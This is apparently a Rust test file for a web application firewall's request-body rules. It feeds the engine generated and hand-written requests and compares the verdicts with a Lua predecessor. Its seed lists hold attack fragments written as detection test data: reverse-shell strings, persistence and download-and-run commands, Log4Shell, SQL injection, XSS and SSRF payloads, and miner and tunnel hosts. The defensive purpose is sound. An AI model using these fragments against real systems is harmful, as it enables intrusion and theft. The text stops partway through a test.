//! The rules on a request's query and body (`src/body.rs`, `src/shell.rs`,
//! `src/texts.rs`, and what of them is data): by hand, and with `CFM_WAF_LUA`
//! (`make test-rust`) against the Lua they were twins of (`frozen_body.lua`: CFM took it out),
//! on made-up requests, and `fixtures/body.tsv` (its answers, recorded; `CFM_WAF_LUA_RECORD=1`
//! writes it anew, CFM's tests hold copies).
use cfm_waf::{Answer, Asked, RuleSet};
use lua::Gen;
use std::collections::BTreeMap;

#[allow(dead_code)]
mod lua;

/// Each with what CFM puts in front of its tag; one that ends in no `:` has none there.
const RULES: [(u32, &str, &str); 23] = [
    (301, "WAF_SQLI", include_str!("fixtures/rule-301.json")),
    (303, "WAF_JS_PROTO:", include_str!("fixtures/rule-303.json")),
    (304, "WAF_B64_INJECT:", include_str!("fixtures/rule-304.json")),
    (305, "WAF_PHP_WRAPPER:", include_str!("fixtures/rule-305.json")),
    (307, "WAF_XXE:", include_str!("fixtures/rule-307.json")),
    (309, "WAF_SQLI_LEXICAL", include_str!("fixtures/rule-309.json")),
    (318, "WAF_SUPERGLOBAL:", include_str!("fixtures/rule-318.json")),
    (319, "WAF_SQLI_UNION_VARIANT", include_str!("fixtures/rule-319.json")),
    (322, "WAF_RCE:REVERSE_SHELL:", include_str!("fixtures/rule-322.json")),
    (323, "WAF_RCE:PERSISTENCE:", include_str!("fixtures/rule-323.json")),
    (324, "WAF_RCE:ROOTKIT:", include_str!("fixtures/rule-324.json")),
    (325, "WAF_RCE:LOLBIN:", include_str!("fixtures/rule-325.json")),
    (326, "WAF_RCE:JAVA_DESERIALIZE:", include_str!("fixtures/rule-326.json")),
    (327, "WAF_RCE:COINMINER:", include_str!("fixtures/rule-327.json")),
    (328, "WAF_CVE:LOG4SHELL:", include_str!("fixtures/rule-328.json")),
    (330, "WAF_XSS_BODY:", include_str!("fixtures/rule-330.json")),
    (331, "WAF_RCE:SHELL_", include_str!("fixtures/rule-331.json")),
    (334, "WAF_SQLI_SHAPE:", include_str!("fixtures/rule-334.json")),
    (601, "WAF_CTRL_CHARS", include_str!("fixtures/rule-601.json")),
    (605, "WAF_CRLF:", include_str!("fixtures/rule-605.json")),
    (606, "WAF_HTTP_SMUGGLING:", include_str!("fixtures/rule-606.json")),
    (701, "WAF_SSRF:", include_str!("fixtures/rule-701.json")),
    (702, "WAF_C2:TUNNEL:", include_str!("fixtures/rule-702.json")),
];

fn load(rules: &[&str]) -> RuleSet {
    let s = RuleSet::load(format!(r#"{{"version": 1, "rules": [{}]}}"#, rules.join(",")).as_bytes());
    assert!(s.error.is_none() && s.not_loaded.is_empty(), "{}", s.summary());
    s
}

#[derive(Clone, Debug, Default)]
struct Req {
    method: &'static str,
    uri: Vec<u8>,
    query: Vec<u8>,
    body: Vec<u8>,
    headers: Vec<(&'static str, Vec<u8>)>,
}

/// CFM's `body_budget`, which it tells the engine.
fn budget(headers: &[(&str, Vec<u8>)]) -> usize {
    let ct = headers.iter().find(|h| h.0.eq_ignore_ascii_case("content-type")).map_or(&b""[..], |h| &h.1);
    let ct = String::from_utf8_lossy(ct).to_lowercase();
    match () {
        _ if ct.contains("multipart/form-data") => 16384,
        _ if ct.contains("application/x-www-form-urlencoded") => 8192,
        _ if ct.contains("/json") || ct.contains("+json") => 32768,
        _ if ct.contains("/xml") || ct.contains("+xml") => 16384,
        _ => 2048,
    }
}

fn ask(s: &RuleSet, r: &Req) -> Answer {
    let headers: Vec<(&[u8], &[u8])> = r.headers.iter().map(|(k, v)| (k.as_bytes(), &v[..])).collect();
    let a = s.ask(&Asked {
        method: r.method.as_bytes(),
        uri: Some(&r.uri),
        query: Some(&r.query),
        body: Some(&r.body),
        body_budget: budget(&r.headers),
        headers: &headers,
        ..Asked::default()
    });
    assert!(a.unread.is_empty() && a.faults.is_empty(), "{a:?} {r:?}");
    a
}

/// The answer as the twin's: `<id>=<reason>` each.
fn told(a: &Answer) -> String {
    let one = |h: &cfm_waf::Hit| {
        let of = RULES.iter().find(|r| r.0 == h.id).unwrap().1;
        let tag = if of.ends_with([':', '_']) { &h.tag[..] } else { "" };
        format!("{}={of}{tag}{}", h.id, if h.number > 0 { "/1" } else { "" })
    };
    let mut all: Vec<_> = a.hits.iter().map(one).collect();
    all.sort();
    all.join(" ")
}

/// As `lua_twins.lua` reads it: each value behind its length.
fn sent(r: &Req) -> Vec<u8> {
    let mut all: Vec<&[u8]> = vec![&r.body, r.method.as_bytes(), &r.uri, &r.uri, &r.query];
    all.extend(r.headers.iter().flat_map(|(k, v)| [k.as_bytes(), v]));
    all.iter().flat_map(|v| [format!("{}:", v.len()).as_bytes(), v].concat()).collect()
}

const NAMES: [&str; 8] =
    ["Content-Type", "Cookie", "Authorization", "X-Forwarded-For", "User-Agent", "Referer", "X-Api-Version", "accept"];
const TYPES: [&str; 12] = [
    "application/x-www-form-urlencoded",
    "application/x-www-form-urlencoded; charset=UTF-8",
    "application/json",
    "application/vnd.api+json",
    "multipart/form-data; boundary=x",
    "text/plain",
    "text/xml",
    "application/soap+xml",
    "Application/XML, x",
    "application/octet-stream",
    "image/png",
    "",
];

fn form(query: &str, body: &str) -> Req {
    Req {
        method: "POST",
        uri: b"/".to_vec(),
        query: query.into(),
        body: body.into(),
        headers: vec![("Content-Type", TYPES[0].into())],
    }
}

/// What each rule is about: hits, near misses, and what stands around both.
fn seeds(id: u32) -> &'static [&'static str] {
    match id {
        301 => &[
            "' or '1'='1", " or 1=1", "1 or%201=1", "1' union select ", "null union select", "union select", "true union select 1", "union%2520select",
            "=0+0+0+1", "1 order by 5--", "2) order by 12 #", "1 procedure analyse(", "1' and 1=1", "1' and 1=1 &", "1' and 1=10", "' or 'a'='a", "\" and ( \"ab\" = \"ab",
            "' or 'a'='ab", "') or('x'='x", "%2527%20or%20%25271%2527%253d%25271", "1/**/union/**/select", "1/*!50000union*/ select", "utl_inaddr.get_host_address(",
        ],
        303 => &["__proto__", "constructor", ".prototype", "[prototype", "constructor.prototype", "constructor[prototype]", "\\u005f_proto__"],
        304 => &[
            "=PD9waHAgZXZhbCgkX1BPU1RbMV0pOw==", "=PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", "=PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg", "=Tzo4OiJzdGRDbGFzcyI6MDp7fQ==",
            "=c3lzdGVtKCdpZCcpOyBhYWFhYWFhYQ==", "=dW5pb24gc2VsZWN0IDEsMiwzLDQsNQ==", "=aGVsbG8gd29ybGQgaGVsbG8gd29ybGQ=", "=$_GET[", "=QUJD", "=eHgkX2dldHh4eHh4eHh4eHh4eA==",
            "=IHhvOjEyOiIgeW86MTI6IiB6IG86MToiYSI=",
        ],
        305 => &["php://input", "phar://a", "data://text", "zip://", "expect://id", "glob://", "php%3a%2f%2f", "php:/", "\"php:\\/\\/filter\""],
        307 => &[
            "<!DOCTYPE a SYSTEM \"http://x\">", "<!DOCTYPE html SYSTEM \"about:legacy-compat\">", "<!ENTITY x SYSTEM 'file:///a'>", "<!ENTITY x PUBLIC \"a\" \"b\">", "<!DOCTYPE a [",
            "<!ENTITY % b \"system\">", "<!doctype html>", " system ", "<!doctype a>\nsystem \"", "<!ENTITY a PUBLIC>", "]>", "public",
        ],
        309 => &[
            "benchmark(1", "extractvalue(", "updatexml(1", "floor(rand(", "randomblob(", " or sleep(5", " and sleep(1", ",sleep(", "(sleep(", "sleep(", "or/**/sleep(", "xor sleep(",
        ],
        318 => &["&_GET[a]=1", "?_post=", "&_SESSION=", "&GLOBALS[x]=", "&_files", "&globals=", "&%5fserver%5b", "&x_get[", "&_env [", ";_cookie=", "&_request.a="],
        319 => &[
            "1 union all select", "' union distinct select", "1 union(select", "1/**/union/**/all/**/select", "1 unionselect", "null union all select", "a union all select", "\"union all  select",
            ")unionalldistinctselect",
        ],
        322 => &["bash -i >& /dev/tcp/", ">/dev/tcp/", "python -c 'import socket", "nc -e /bin/", "ncat -e /bin/", "nc.traditional -e", "import pty;pty.spawn", "mkfifo /tmp/", "bash+-i+>%26+/dev/tcp/"],
        323 => &["crontab -e", "(crontab -l;", ">> ~/.bashrc", "[unit]\nexecstart=/", ">/etc/cron.d/", ">> ~/.ssh/authorized_keys", "crontab+-e", "crontab  -e"],
        324 => &["/dev/mem", "/dev/memory", "/dev/mem_", "/dev/kmem", "/dev/kmem ", "ld_preload=/", "insmod /tmp/", ">/etc/ld.so.preload", "LD_PRELOAD=\"/", "/dev/mem\x00"],
        325 => &["certutil -urlcache -split", "bitsadmin /transfer", "iex(iwr ", ".DownloadString(", "wget -O /tmp/", "curl -o /tmp/", "-EncodedCommand ", ".downloadfile("],
        326 => &["rO0AB", "=rO0ABXNy", "xrO0AB", "aced0005", "=ACED0005", "0aced0005", "aced00050005", "\u{ac}", ";rO0ABQ", "/rO0AB", "RO0AB", "-aced0005", "aced000"],
        327 => &["xmrig --url", "xmrig -o ", "supportxmr.com", "pool.minexmr.com", "fr.minexmr.com", "nanopool.org", "monerod -p ", "ethminer --pool", "xmr-stak -o "],
        328 => &[
            "${jndi:ldap://x}", "${${lower:j}ndi:x}", "${::-j}", "${env:A}", "${${env:X:-j}ndi:a}", "${sys:x}", "${", "}", "${date:'j'}", "${${date:'j'}ndi:}", "${a:-${b:-jndi:x}}", "${upper:",
            "${main:0}", "${base64:a}", "%2524%257bjndi:", "%24%7Bjndi:x%7D", "${j${k:-n}di:x}", "${x${upper:jndi}:a}", "$%7bjndi:", "${jn${::-d}i:a}", "${a}", "$", "{", "jndi:",
        ],
        330 => &[
            "<script>", "<script/x", "<scripts", "<img src=x onerror=1", "<b onfoo=1 onclick=2>", "\"onclick=", "' a onmouseover =", "\" x=1 onclick=", "<a \"onload+=", "<x on=1", "<svg/onload=", "<1 onload=",
            "'/onfocus=", "`onpaste=", "`  x onselect=", "onclick=1", "<p onerror", "<div onclick<b onload=1", "\" onfoo=\"onload=", "xonload=", "<i a\nonerror\n=",
        ],
        331 => &[
            "wget http://x/a.php", "wget http://x/a.txt", "wget -O a.php http://x", "wget -qO- x.php", "curl -o /tmp/x.php http://a", "curl -O http://x/a.php", "curl http://x/a.php", "curl --output a.phtml x",
            "|tee a.php", "tee a.php", "echo '<?php' > a.php", "echo x >> .htaccess", "echo x > a.txt", "cat a >b.inc", "touch -t 2001 a", "touch -r a b", "touch a", "touch -- -r", "printf x>c.php5", "base64 -d x >y.phar",
            "$(wget x/y.php)", "sh -c \"wget http://x/y.php\"", "sudo wget http://x/y.php", "A=1 wget http://x/y.php", "a=1&wget http://x/y.php", "/usr/bin/wget http://x/y.php", "xxd -r >a.php", "php -r 1 > \"b.php\"",
            "echo a 2>&1 > 'c.php'", "echo x &> d.php", "wget --spider http://x/y.php", "{\"cmd\":\"wget http://x/y.php\"}", "curl -sSLo a.php u", "wget http://x/y.php?z", "nice nohup env touch -d 1 x", "gzip -c a > x.PHP",
            "python3 -c 1 >| z.php", "touch\\t-r", "echo \\\"x\\\" > \\\"a.php\\\"", "perl x>a.pht", "tee -a x.php", "touch --date=1 a", "touch --reference a", "openssl x >.user.ini",
        ],
        334 => &[
            "union select null,", "union all select 1", "union select 0x1f", "union distinct select 'a'", "union (select concat(1)", "union select @@version", "union select a", "union select -1#", "union select \"b\" --",
            "chr(113)||chr(1", "char(12)||(char(3", "chr(1) + chr(2", "chr(1)+chr(2", "chr(1234)||chr(1", "/*!50000union", "/*m!a", "/*! 5", "/*!123", "and 123=123", "or 12=12", "and 1234=1234x", "or (999 = 999)", "and 123=1234", "and 123=123 x", "and 123=123 --",
            "or 555=555_", "order by 1-- -", "order+by+10----", "order by x--", "and sleep (5)", "select sleep ( 5 )", "xor sleep (5)", "union select f(1),",
        ],
        601 => &["\x01", "\x0b", "\x1e", "\x1f", "\t", "\r\n", "\x7f", "\x00", "\x08"],
        605 => &[
            "\r\ncontent-type:", "\ncontent-length :", "\r\nset-cookie: a=b", "\r\n location:", "%0d%0acontent-type:", "%0d%0aSet-Cookie:", "%0alocation:", "%0dlocation:", "\r\nx: 1\r\ncontent-type:", "location:", "\nlocation", "%0a", "\r\n--content-type:",
        ],
        606 => &[
            " http/1.1", "get / http/1.1", "POST /x HTTP/1.0", "\"GET / HTTP/1.1\" 200", "\"GET / HTTP/1.1\" 200 5", "\"GET / HTTP/1.1\" 2000", "get  /a?b  http/2", "get / http/x", "xget / http/1", "unlock /a http/1", "+http/", "get+/+http/1.1", "copy a http/1", "head /%20http/1",
            "propfind / http/1.1", "patch /x\thttp/1",
        ],
        701 => &[
            "file://", "gopher://", "dict://", "ldap://", "ldaps://", "tftp://", "sftp://", "ftp://", "stratum+tcp://", "http://0177.0.0.1", "http://0177.00.00.01/", "http://0x7f000001/", "http://0x7f0000012", "http://2130706433/", "http://4294967296", "http://21307064331",
            "http://4294967295", "file:%2f%2f", "tel://2102345678", "tel://2102345678", "tel://0x7f000001", "hotel://2130706433", "-tel://2130706433", "ftps://2130706433", "x://0177.00.00.01", "xhttps://0x7f000001 ", "http:\\/\\/2130706433",
            // ordinary content, and what it may not be
            "(file:///a/b.js:1:2)", "(file:///srv/x-y_z.min.js:10:5)", "(file:///.js:1:2)", "(file:///a.js:1:2", "(file:///a.js:1:)", "(file:///a/b.php:1:2)", "(file:///a/b.js:1)",
            "<a href=\"file:///c:/users/x/a.pdf\">x</a>", "<a class=\"b\" href=\\\"file:///D:/Users/x\\\">", "<a+href='file:///c:/users/", "<img src=\"file:///c:/users/x\">",
            "file:///c:/users/", "<a href=", "<a ", "../", "..\\", "&#46;", "&amp;", "amp;", "&period;", "&lt;", "&gt;", "&lt;base", "<base ", "xml:base", "&nbsp;", "\\u002e", ".\\t.", ". ./", ".<b>./", "..<b>/",
            ".é./", "...</p>", ".&zwnj;./", ".&lt;b&gt;./", "%252541", ".\\./", ".\u{e9}./",
        ],
        702 => &[
            "pastebin.com/raw/", "ix.io/", "matrix.io/", "http://ix.io/a", "raw.githubusercontent.com/", "gist.githubusercontent.com/", "webhook.site/", "a.ngrok.io/", "xngrok-free.app/", "0x0.st/", "api.telegram.org/bot", "cdn.discordapp.com/attachments/", "transfer.sh/", "serveo.net/",
            "loca.lt/",
        ],
        _ => unreachable!(),
    }
}

const GLUE: [&str; 48] = [
    " ", "+", "%20", "%2520", "\t", "\n", "\r\n", "\\n", "\\t", "\x0b", "/**/", "/*", "*/", "--", "-- -", "#", "&", "=", "a=", "&b=", "?", ";", "|", "`", "'", "\"", "\\\"", "(", ")", "{", "}", "[", "]", ":", ",", ".", "/",
    "\\", "<", ">", "1", "0", "x", "_", "%", "é", "%00", "$",
];

/// The strings of a rule's file.
fn strings(rule: &str) -> Vec<Vec<u8>> {
    let (mut out, mut of): (Vec<Vec<u8>>, Option<Vec<u8>>) = (Vec::new(), None);
    let mut c = rule.bytes();
    while let Some(b) = c.next() {
        match (b, &mut of) {
            (b'"', Some(_)) => out.extend(of.take()),
            (b'"', None) => of = Some(Vec::new()),
            (b'\\', Some(v)) => v.push(c.next().map(|b| if b == b'n' { b'\n' } else { b }).unwrap()),
            (b, Some(v)) => v.push(b),
            _ => {}
        }
    }
    // no tags, no names of the file's own
    out.retain(|v| v.len() > 2 && v.iter().any(|c| !c.is_ascii_uppercase() && !b"_0123456789".contains(c)));
    let at = out.iter().position(|v| v == b"phase").unwrap();
    out.split_off(at + 2)
}

fn base64(v: &[u8]) -> Vec<u8> {
    let d = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = Vec::new();
    for c in v.chunks(3) {
        let n = c.iter().fold(0, |n, &b| n << 8 | usize::from(b)) << (8 * (3 - c.len()));
        out.extend((0..=c.len()).map(|i| d[n >> (18 - 6 * i) & 63]));
        out.extend(&b"=="[c.len() - 1..]);
    }
    out
}

/// One of the rule's.
fn one(g: &mut Gen, id: u32, of: &[Vec<u8>]) -> Vec<u8> {
    let own = seeds(id);
    let v = |g: &mut Gen| match g.next(own.len() + of.len().min(3 * own.len())) {
        i if i < own.len() => bytes(own[i]),
        _ => of[g.next(of.len())].clone(),
    };
    match (id, g.next(3)) {
        (304, 0) => {
            let x = v(g);
            let mut v = [&x[..], &b" 0123456789abcdef"[..12 + g.next(5)]].concat();
            v.rotate_right(g.next(6));
            [b"=", &base64(&v)[..]].concat()
        }
        (606, 0) => {
            let verbs = "get post head put delete options patch connect trace track propfind proppatch mkcol copy move lock unlock";
            let verbs: Vec<_> = verbs.split(' ').collect();
            format!("{} /a http/1.1", verbs[g.next(verbs.len())]).into()
        }
        (318, 0) => {
            let names = ["_get", "_post", "_request", "_cookie", "_server", "_env", "_files", "_session", "globals"];
            format!("&{}{}", names[g.next(9)], ["=", "[", "a=", ""][g.next(4)]).into()
        }
        (330, 0 | 1) => {
            let (n, all) = (g.next(of.len()), ["<b x {}=", "\"{} =", "' y={}=", "<svg/{}+=", "`/a {}=", "<a\"{}=", "<{}="]);
            let name = String::from_utf8_lossy(&of[n]).into_owned();
            all[g.next(7)].replace("{}", &name).into()
        }
        // a link or a frame that is let go, and what may stand between two dots behind it
        (701, 0 | 1) => {
            let mut v = ["<a href=\"file:///c:/users/", "<a x href='file:///D:/users/", "(file:///a.js:1:2)", ""][g.next(4)].to_string();
            let of = [
                ".", ".", ".", "/", "\\", "<b>", "<", ">", "&lt;", "&gt;", "&nbsp;", "&amp;", "amp;", "&", ";", "#46;", "\n", "\x7f", "\\t", "\\f", "\\r", "\\", "t", "n", "u002e", " ", "é", "-", "a", "%", "%25", "2e", "&sol", "&ta", "b;", "base", ":", "\">",
                "&bsol;", "&tab;", "&newline;", "&period;", "&#", "&num;", "&percnt;", "\\b", "\\056", "tel://2102345678", "tel", "<base", ":base",
                "ftp://a", " ftp://", "sftp://", "1.2.3", "http://", "0x7f000001", "2130706433", "://", "http://2130706433", "https://0x7f000001",
            ];
            (0..g.next(9)).for_each(|_| v.push_str(of[g.next(of.len())]));
            v.into()
        }
        (328, 0) if g.next(4) == 0 => ["${a".repeat(7 + g.next(5)), "}".repeat(9 + g.next(4))].concat().into(),
        _ => v(g),
    }
}

fn bytes(s: &str) -> Vec<u8> {
    match s {
        // no character of UTF-8's
        "\u{ac}" => b"\xac\xed\x00\x05".to_vec(),
        "\u{e9}" => b"\xc3".to_vec(),
        s => s.into(),
    }
}

/// A few of the rule's own and what stands between, changed here and there.
fn some(g: &mut Gen, id: u32, most: usize) -> Vec<u8> {
    let rule = RULES.iter().find(|r| r.0 == id).unwrap().2;
    let of = strings(rule);
    let mut v = Vec::new();
    for i in 0..1 + g.next(most) {
        match g.next(3) {
            0 if i > 0 => v.extend(one(g, id, &of)),
            _ if i == 0 => {
                if g.next(3) == 0 {
                    v.extend(GLUE[g.next(GLUE.len())].bytes());
                }
                v.extend(one(g, id, &of));
            }
            _ => v.extend(GLUE[g.next(GLUE.len())].bytes()),
        }
    }
    for _ in 0..[0, 0, 0, 1, 1, 2][g.next(6)] {
        let at = g.next(v.len() + 1);
        match g.next(5) {
            0 if at < v.len() => _ = v.remove(at),
            1 => _ = v.splice(at..at, bytes(GLUE[g.next(GLUE.len())])),
            2 if at < v.len() => v[at] = GLUE[g.next(GLUE.len())].as_bytes()[0],
            3 => v.truncate(at),
            4 => v.insert(at, g.next(256) as u8),
            _ => {}
        }
    }
    let encode = |v: &[u8], all: bool| -> Vec<u8> {
        let plain = |c: u8| c.is_ascii_alphanumeric() || b"-_.".contains(&c) && !all;
        v.iter().flat_map(|&c| if plain(c) { vec![c] } else { format!("%{c:02X}").into_bytes() }).collect()
    };
    match g.next(12) {
        0 => v.make_ascii_uppercase(),
        1 | 2 => v = encode(&v, false),
        3 => v = encode(&encode(&v, false), false),
        4 => v = encode(&v, true),
        5 => v = v.iter().flat_map(|&c| if c.is_ascii_punctuation() { format!("\\u{:04x}", c).into_bytes() } else { vec![c] }).collect(),
        _ => {}
    }
    v
}

fn near(g: &mut Gen, id: u32) -> Req {
    let mut r = Req { method: ["POST", "POST", "POST", "GET", "PUT"][g.next(5)], uri: b"/".to_vec(), ..Req::default() };
    let posted = matches!(id, 304 | 307 | 330) && g.next(8) > 0;
    if posted {
        r.method = "POST";
    }
    match g.next(24) {
        0 => r.uri = b"/a/wp-admin/async-upload.php".to_vec(),
        5..=10 if id == 701 => r.uri = [&b"/wp-admin/admin.php"[..], b"/wp-admin/", b"/WP-admin/", b"/wp-admin"][g.next(4)].to_vec(),
        1 => r.uri = b"/wp-json/optimization-detective/v1/url-metrics:store".to_vec(),
        2 => r.query = b"rest_route=/optimization-detective/v1/url-metrics:store&".to_vec(),
        3 | 4 => r.uri.extend(some(g, id, 3)),
        _ => {}
    }
    let at = if posted { 3 + g.next(3) } else { g.next(8) };
    if at < 3 || at == 7 {
        r.query.extend([&b"a="[..], b"", b"a=1&"][g.next(3)]);
        r.query.extend(some(g, id, 5));
    }
    if at > 1 && at < 6 || at == 7 || g.next(6) == 0 {
        r.body = [&b"a="[..], b"", b"{\"a\":\"", b" [", b"a=1&b="][g.next(5)].to_vec();
        r.body.extend(some(g, id, 7));
    }
    let mut ct = TYPES[g.next(TYPES.len())];
    if g.next(2) == 0 {
        ct = TYPES[0];
    }
    if !ct.is_empty() {
        r.headers.push((NAMES[0], ct.into()));
    }
    if at == 6 || g.next(12) == 0 {
        let name = NAMES[1 + g.next(NAMES.len() - 1)];
        r.headers.push((name, some(g, id, 3)));
        if g.next(6) == 0 {
            r.headers.push((name, b"x".to_vec()));
        }
        // none of these gets this far
        r.headers.iter_mut().for_each(|h| h.1.retain(|c| !b"\0\r\n".contains(c)));
    }
    // to where a command's window ends
    if id == 331 && g.next(8) == 0 {
        let (quote, y) = (["\\\"", "\\\"", "\"", "'"][g.next(4)], "y".repeat(4070 + g.next(24)));
        let of = ["wget -O Q/a b/Y.phpQ ", "curl -o Qa bY.phpQ x", "wget Qx -O a.php Y Q ", "curl QY Q -o a.php ", "tee QY Q a.php", "echo QYQ > a.php"];
        r.body = of[g.next(of.len())].replace('Q', quote).replace('Y', &y).into_bytes();
    }
    // to where the texts end, now and then
    if g.next(10) == 0 {
        let v = if g.next(2) == 0 { &mut r.query } else { &mut r.body };
        let n = [400, 2030, 2040, 2046, 2048, 4090, 8170, 8180, 8190, 8192, 16380, 32760][g.next(12)] + g.next(8);
        let at = g.next(v.len() + 1);
        v.splice(at..at, vec![b"yA& "[g.next(4)]; n]);
    }
    r
}

/// Which header of several is told of is chance in the Lua: only that it is one, and
/// whether of the kinds that may challenge or of those that never do.
fn less(s: &str, r: &Req) -> String {
    let many = r.headers.len() > 1;
    let strong = |w: &str| ["JNDI", "DEFAULT_VAL", "LOWER", "UPPER", "RESOLVED", "DEEP"].iter().any(|t| w.contains(&format!(":{t}:HDR:")));
    let of = |w| if strong(w) { "328=HDR:strong" } else { "328=HDR:weak" };
    s.split(' ').map(|w| if many && w.contains(":HDR:") { of(w) } else { w }).collect::<Vec<_>>().join(" ")
}

/// 330 on a request of an admin's is CFM's to drop (`xss_body_admin_request`), and so is
/// 701's `ftp://` there. 605's look at the path never had a Lua (`templates.rs`).
fn drops(s: &str, r: &Req) -> String {
    let auth = |h: &(&str, Vec<u8>)| h.0 == "Authorization";
    let ours = r.uri.to_ascii_lowercase().windows(10).any(|w| w == b"/wp-admin/") || r.headers.iter().any(auth);
    let ftp = r.uri.starts_with(b"/wp-admin/");
    s.split(' ').filter(|w| !(*w == "605=WAF_CRLF:CRLF_PATH" || ours && w.starts_with("330=") || ftp && w.ends_with(":SSRF_FTP"))).collect::<Vec<_>>().join(" ")
}

#[test]
fn by_hand() {
    let s = load(&RULES.map(|r| r.2));
    let long = "y".repeat(8180);
    for (query, body, want) in [
        ("a=1' union select 1", "", "301=WAF_SQLI 334=WAF_SQLI_SHAPE:UNION_OPERAND"),
        ("", "a=x' or 'a'='a", ""),
        ("a=x' or 'a'='a", "", "301=WAF_SQLI"),
        ("a=x' or 'a'='ab", "", ""),
        ("", "a=__proto__", "303=WAF_JS_PROTO:JS_PROTO_PROTO"),
        ("", "a=PD9waHAgZXZhbCgkX1BPU1RbMV0pOw==", "304=WAF_B64_INJECT:B64_SUPERGLOBAL"),
        ("", "a=<!DOCTYPE a SYSTEM \"x\">", "307=WAF_XXE:XXE_SYSTEM/1"),
        ("", "<!DOCTYPE html SYSTEM \"about:legacy-compat\">", "307=WAF_XXE:XXE_SYSTEM"),
        ("a=/dev/memory /dev/mem", "", "324=WAF_RCE:ROOTKIT:DEV_MEM_ACCESS"),
        ("a=/dev/memory", "", ""),
        ("a=${${date:'j'}ndi:x}", "", "328=WAF_CVE:LOG4SHELL:RESOLVED"),
        ("", "a=<b onfoo=1 onclick=2>", ""),
        ("", "a=<b a onclick =2>", "330=WAF_XSS_BODY:TAG_HANDLER"),
        ("", "a=;sudo wget http://x/a.php", "331=WAF_RCE:SHELL_FETCH_TO_EXEC"),
        ("", "a=1&wget http://x/a.php", "331=WAF_RCE:SHELL_FETCH_TO_EXEC"),
        ("", "a=x wget http://x/a.php", ""),
        ("a=%0d%0aset-cookie:b", "", "605=WAF_CRLF:CRLF_URL_ENCODED"),
        ("a=http://2130706433/", "", "701=WAF_SSRF:SSRF_DWORD_IP"),
        ("a=tel://2102345678", "", ""),
        ("a=ftps://2130706433", "", "701=WAF_SSRF:SSRF_DWORD_IP"),
        ("a=tel://0x7f000001", "", "701=WAF_SSRF:SSRF_HEX_IP"),
        ("", "a=(file:///a/b.js:1:2)&b=tel://2102345678", ""),
        ("", "a=(file:///a/b.js:1:2)&b=http://2130706433", "701=WAF_SSRF:SSRF_DWORD_IP"),
        ("a=../x", "a=(file:///a/b.js:1:2)", "701=WAF_SSRF:SSRF_FILE"),
        ("", "a=<a href=\"file:///C:/Users/x/a.pdf\">x</a>", ""),
        ("", "a=<a href=\"file:///C:/Users/x/a.pdf\">x</a>gopher://a", "701=WAF_SSRF:SSRF_GOPHER"),
        ("a=http://matrix.io/", "a=http://ix.io/", "702=WAF_C2:TUNNEL:IX_IO"),
        ("", "a=http://raw.githubusercontent.com/", ""),
        ("", &format!("a={long}php://a"), "305=WAF_PHP_WRAPPER:WRAP_PHP"),
        ("", &format!("a={long}yyyyyphp://a"), ""),
        // what closes a quote starts with the last byte a command is read for, or behind it
        ("", &format!("wget -O \\\"/a b/{}.php\\\" ", &long[..4081]), "331=WAF_RCE:SHELL_FETCH_TO_EXEC"),
        ("", &format!("wget -O \\\"/a b/{}.php\\\" ", &long[..4082]), ""),
        ("", &format!("wget \\\"x -O {}.php\\\" ", &long[..4084]), ""),
        ("", &format!("wget \\\"x -O {}.php\\\" ", &long[..4085]), "331=WAF_RCE:SHELL_FETCH_TO_EXEC"),
    ] {
        assert_eq!(told(&ask(&s, &form(query, body))), want, "{query} {}", &body[..body.len().min(80)]);
    }
}

/// 303 reads all that is held of a body (32 KB), whatever is read of its type, for the shapes an attack gives the word; the
/// word alone, which a library that somebody saves has too, it looks for where it always did.
#[test]
fn past_what_the_others_read() {
    let s = load(&[RULES[1].2]);
    let boundary = "multipart/form-data; boundary=b";
    let part = |name: &str, value: &str| format!("--b\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n");
    let pad = part("p", &"y".repeat(20_000));
    let script = |js: &str| format!("code={}&more=1", js.replace('&', "%26").replace('=', "%3D"));
    for (kind, body, want) in [
        // padded to stand behind 16 KB
        (boundary, pad.clone() + &part("0", r#"{"then":"$1:__proto__:then"}"#), "DEEP"),
        (boundary, pad.clone() + &part("__proto__[admin]", "1"), "DEEP"),
        (boundary, pad.clone() + &part("a[__proto__][admin]", "1"), "DEEP"),
        (boundary, pad.clone() + &part("0", r#"{"a":1,"__proto__":{"admin":1}}"#), "DEEP"),
        (boundary, pad.clone() + &part("0", r#"{"__proto__":{"admin":1}}"#), "DEEP"),
        // as Python and the printers of other languages write it
        (boundary, pad.clone() + &part("0", r#"{"a": 1, "__proto__": {"x": 1}}"#), "DEEP"),
        (boundary, pad.clone() + &part("0", "{\n\"__proto__\": {}}"), "DEEP"),
        (boundary, pad.clone() + &part("0", "{\n\t\"__proto__\": {}}"), "DEEP"),
        (boundary, pad.clone() + &part("0", r#"{"a":1,"__proto__" :{}}"#), "DEEP"),
        (TYPES[0], format!("p={}&a=%7B%0A%20%20%22__proto__%22%3A+1%7D", "y".repeat(9000)), "DEEP"),
        (boundary, part("0", "$1:__proto__:then") + &pad, "PROTO"),
        // a form is read to 8 KB
        (TYPES[0], format!("p={}&a%5B__proto__%5D%5Bx%5D=1", "y".repeat(9000)), "DEEP"),
        (TYPES[0], format!("p={}&__proto__%5Bx%5D=1", "y".repeat(9000)), "DEEP"),
        (TYPES[0], format!("p={}&a=%255B__proto__%255D", "y".repeat(9000)), "DEEP"),
        // a type that is read to 2 KB, none at all, and JSON, which is read to the end as it is
        ("text/plain;charset=UTF-8", format!("{}[{{\"__proto__\":1}}]", "y".repeat(3000)), "DEEP"),
        ("", format!("{}[\"$1:__proto__:a\"]", "y".repeat(3000)), "DEEP"),
        ("application/json", format!("{{\"p\":\"{}\",\"\\u005f_proto__\":1}}", "y".repeat(30_000)), "PROTO"),
        // code that somebody saves, in a form and as a file
        (TYPES[0], format!("p={}&{}", "y".repeat(9000), script(r#"if(k==="__proto__")return;a.__proto__=b;c&&d.__proto__;e?"__proto__":f"#)), ""),
        (boundary, pad.clone() + &part("code", r#"var o=Object.create(null);if(!("__proto__"in o)){a.__proto__.b=1;q!=="__proto__":a"#), ""),
        // and not behind what is held
        (boundary, part("p", &"y".repeat(33_000))[..32_768].to_string(), ""),
    ] {
        let mut r = form("", &body);
        r.headers = vec![("Content-Type", kind.into())];
        let want = if want.is_empty() { String::new() } else { format!("303=WAF_JS_PROTO:JS_PROTO_{want}") };
